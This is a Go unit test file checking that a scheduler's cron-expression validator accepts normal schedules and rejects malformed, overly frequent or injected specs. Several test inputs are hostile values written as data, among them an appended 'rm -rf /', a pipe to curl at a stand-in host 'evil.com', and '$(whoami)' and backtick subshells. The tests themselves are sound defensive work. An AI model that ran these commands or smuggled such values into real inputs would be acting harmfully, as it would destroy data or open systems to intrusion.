package scheduler

import (
	"strings"
	"testing"
)

func TestValidateCronExpression(t *testing.T) {
	tests := []struct {
		name        string
		spec        string
		expectErr   bool
		errContains string
	}{
		// Valid cases
		{
			name:      "Valid standard 5-field daily at 2am",
			spec:      "0 2 * * *",
			expectErr: false,
		},
		{
			name:      "Valid standard 5-field daily at 8am",
			spec:      "0 8 * * *",
			expectErr: false,
		},
		{
			name:      "Valid 6-field with second 0",
			spec:      "0 0 2 * * *",
			expectErr: false,
		},
		{
			name:      "Valid every 2 hours",
			spec:      "0 */2 * * *",
			expectErr: false,
		},
		{
			name:      "Valid every 1 hour",
			spec:      "0 * * * *",
			expectErr: false,
		},
		{
			name:      "Valid workdays at 9:30",
			spec:      "30 9 * * 1-5",
			expectErr: false,
		},
		{
			name:      "Valid monthly on the 1st",
			spec:      "0 0 1 * *",
			expectErr: false,
		},

		// Command injection attempts
		{
			name:        "Command injection semicolon and rm",
			spec:        "0 2 * * *; rm -rf /",
			expectErr:   true,
			errContains: "非法字符",
		},
		{
			name:        "Command injection pipe and curl",
			spec:        "0 2 * * * | curl http://evil.com",
			expectErr:   true,
			errContains: "非法字符",
		},
		{
			name:        "Command injection subshell",
			spec:        "0 2 * * $(whoami)",
			expectErr:   true,
			errContains: "非法字符",
		},
		{
			name:        "Command injection backtick",
			spec:        "0 2 * * `id`",
			expectErr:   true,
			errContains: "非法字符",
		},
		{
			name:        "Cron macro injection",
			spec:        "@every 1s",
			expectErr:   true,
			errContains: "非法字符",
		},

		// DoS / High-frequency attacks
		{
			name:        "Every minute DoS",
			spec:        "* * * * *",
			expectErr:   true,
			errContains: "执行频率过高",
		},
		{
			name:        "Every 1 minute DoS",
			spec:        "*/1 * * * *",
			expectErr:   true,
			errContains: "执行频率过高",
		},
		{
			name:        "Every 5 minutes DoS",
			spec:        "*/5 * * * *",
			expectErr:   true,
			errContains: "执行频率过高",
		},
		{
			name:        "Every 10 minutes DoS",
			spec:        "*/10 * * * *",
			expectErr:   true,
			errContains: "执行频率过高",
		},
		{
			name:        "Multiple minute comma list DoS",
			spec:        "0,1,2,3 * * * *",
			expectErr:   true,
			errContains: "执行频率过高",
		},
		{
			name:        "Second level high frequency 6-field",
			spec:        "* * * * * *",
			expectErr:   true,
			errContains: "秒字段仅允许固定为 0",
		},
		{
			name:        "Non-zero second field",
			spec:        "*/5 0 2 * * *",
			expectErr:   true,
			errContains: "秒字段仅允许固定为 0",
		},

		// Syntax errors
		{
			name:        "Empty string",
			spec:        "",
			expectErr:   true,
			errContains: "不能为空",
		},
		{
			name:        "Whitespace only",
			spec:        "   ",
			expectErr:   true,
			errContains: "不能为空",
		},
		{
			name:        "Too few fields",
			spec:        "0 2 *",
			expectErr:   true,
			errContains: "字段数量错误",
		},
		{
			name:        "Too many fields",
			spec:        "0 0 0 2 * * *",
			expectErr:   true,
			errContains: "字段数量错误",
		},
		{
			name:        "Invalid minute range (99)",
			spec:        "99 2 * * *",
			expectErr:   true,
			errContains: "语法解析失败",
		},
		{
			name:        "Invalid hour range (30)",
			spec:        "0 30 * * *",
			expectErr:   true,
			errContains: "语法解析失败",
		},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			res, err := ValidateCronExpression(tt.spec)
			if tt.expectErr {
				if err == nil {
					t.Fatalf("expected error for spec %q, but got nil", tt.spec)
				}
				if tt.errContains != "" && !strings.Contains(err.Error(), tt.errContains) {
					t.Fatalf("expected error message to contain %q, but got: %v", tt.errContains, err)
				}
			} else {
				if err != nil {
					t.Fatalf("unexpected error for spec %q: %v", tt.spec, err)
				}
				if res == nil || res.NormalizedSpec == "" {
					t.Fatalf("expected parsed result, got nil/empty")
				}
			}
		})
	}
}
